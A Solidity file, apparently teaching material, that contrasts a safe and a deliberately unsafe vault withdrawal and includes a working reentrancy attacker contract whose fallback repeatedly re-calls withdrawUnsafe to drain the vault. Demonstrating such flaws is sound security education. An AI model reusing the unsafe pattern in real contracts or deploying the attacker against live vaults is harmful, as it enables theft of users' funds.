// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

interface IVault {
    function deposit() external payable;
    function withdrawSafe(address payable holder) external;
    function withdrawUnsafe(address payable holder) external;
}

contract Vault is IVault {
    mapping(address => uint256) public balance;

    function deposit() external payable {
        balance[msg.sender] += msg.value;
    }

    function withdrawSafe(address payable holder) external {

        uint256 amount = balance[holder];
        require(amount > 0, "Vault: Zero balance");


        require(holder == msg.sender, "Vault: Can only withdraw own funds");

        balance[holder] = 0;

        (bool success, ) = holder.call{value: amount}("");
        require(success, "Vault: ETH transfer failed");

    }

    function withdrawUnsafe(address payable holder) external {

        uint256 amount = balance[holder];
        require(amount > 0, "Vault: Zero balance");

        require(holder == msg.sender, "Vault: Can only withdraw own funds");


        (bool success, ) = holder.call{value: amount}("");
        require(success, "Vault: ETH transfer failed");


        balance[holder] = 0;
    }
}


interface IAttacker {
    function depositToVault(address vault) external payable;
    function attack(address vault) external;
}

contract Attacker is IAttacker {

    address public vaultAddress;

    function depositToVault(address vault) external payable {
        vaultAddress = vault;
        IVault(vault).deposit{value: msg.value}();
    }


    fallback() external payable {

        if (address(vaultAddress).balance > 0.0001 ether) {
            IVault(vaultAddress).withdrawUnsafe(payable(address(this)));
        }

    }

    function attack(address vault) external {
        vaultAddress = vault;

        IVault(vault).withdrawUnsafe(payable(address(this)));
    }

    function getVaultBalance(address vault) external view returns (uint256) {
        return address(vault).balance;
    }
}